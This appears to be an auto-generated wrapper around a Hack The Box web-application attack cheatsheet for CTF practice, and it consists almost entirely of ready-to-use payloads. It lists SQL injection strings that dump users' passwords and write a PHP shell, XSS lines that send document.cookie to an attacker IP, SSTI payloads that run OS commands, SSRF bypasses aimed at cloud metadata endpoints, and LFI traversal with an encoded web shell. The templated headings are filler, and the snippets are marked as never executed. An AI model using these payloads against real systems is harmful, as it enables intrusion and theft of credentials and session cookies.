# Web Application Attack Cheatsheet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CCC29CC307A4B8F1`
> Repository: momenbasel/htb-writeups
> Original path: resources/cheatsheets/web-application.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/web-application.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Hack The Box
**Difficulty:** 

## Description

Public hack the box write-up for Web Application Attack Cheatsheet.

## Concept

Reproduce the documented solution for Web Application Attack Cheatsheet and recover the flag.

## Objective

Reproduce the documented solution for Web Application Attack Cheatsheet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/5 snippets parsed; none executed.

## Indicators

- Reconnaissance
- SQL Injection
- Cross-Site Scripting (XSS)
- Server-Side Template Injection (SSTI)
- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

gobuster, ffuf, feroxbuster, burpsuite, sqlmap, curl, python, file, hashcat, john

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Directory brute-force
gobuster dir -u http://10.10.10.X -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -t 50
feroxbuster -u http://10.10.10.X -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt

# File discovery
gobuster dir -u http://10.10.10.X -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -x php,asp,aspx,jsp,txt,html,js,bak,old

# Vhost/subdomain discovery
gobuster vhost -u http://domain.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain
ffuf -u http://domain.htb -H "Host: FUZZ.domain.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 

# Parameter fuzzing
ffuf -u http://10.10.10.X/page?FUZZ=test -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs 

# Technology fingerprint
whatweb http://10.10.10.X
wappalyzer (browser extension)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
# Detection
' OR 1=1--
" OR 1=1--
' OR '1'='1
1' ORDER BY 10-- -

# Union-based
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT 1,2,3-- -
' UNION SELECT username,password,3 FROM users-- -

# Error-based (MySQL)
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))-- -

# Time-based blind
' AND SLEEP(5)-- -
'; WAITFOR DELAY '0:0:5'-- -

# SQLMap
sqlmap -u "http://10.10.10.X/page?id=1" --batch --dbs
sqlmap -u "http://10.10.10.X/page?id=1" -D dbname --tables
sqlmap -u "http://10.10.10.X/page?id=1" -D dbname -T users --dump
sqlmap -r request.txt --batch --dbs  # From Burp saved request

# Out-of-band
' UNION SELECT LOAD_FILE('/etc/passwd'),2,3-- -
' UNION SELECT 1,2,3 INTO OUTFILE '/var/www/html/shell.php'-- -
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:

alert(1)

">alert(1)
'-alert(1)-'

new Image().src="http://10.10.14.X/?c="+document.cookie
fetch('http://10.10.14.X/?c='+document.cookie)

alert(1)
alert`1`

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** # Detection
{{7*7}}
${7*7}

#{7*7}
${{7*7}}

# Jinja2 (Python/Flask)
{{config}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()}}

# Twig (PHP)
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# Freemarker (Java)
${ex("id")}

# ERB (Ruby)

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
# Basic
http://127.0.0.1
http://localhost
http://0.0.0.0

# Bypass filters
http://0177.0.0.1          # Octal
http://2130706433           # Decimal
http://0x7f000001           # Hex
http://127.1                # Short
http://[::1]                # IPv6
http://127.0.0.1.nip.io    # DNS rebinding

# Cloud metadata
http://{target_ip}/latest/meta-data/   # AWS
http://metadata.google.internal/            # GCP
http://{target_ip}/metadata/instance    # Azure

# Internal port scanning
http://127.0.0.1:PORT/

# File read via file://
file:///etc/passwd

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
# Basic
../../../etc/passwd
....//....//....//etc/passwd

# Null byte (PHP < 5.3)
../../../etc/passwd%00

# Double encoding
%252e%252e%252f%252e%252e%252fetc/passwd

# PHP wrappers
php://filter/convert.base64-encode/resource=index.php
php://input (POST data as PHP code)
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=
expect://id

# Log poisoning
/var/log/apache2/access.log  (inject PHP in User-Agent)
/var/log/auth.log            (inject PHP in SSH username)
/proc/self/environ           (inject PHP in User-Agent header)

# Path traversal with wrappers
php://filter/read=convert.base64-encode/resource=../../../etc/passwd

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `resources/cheatsheets/web-application.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/web-application.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
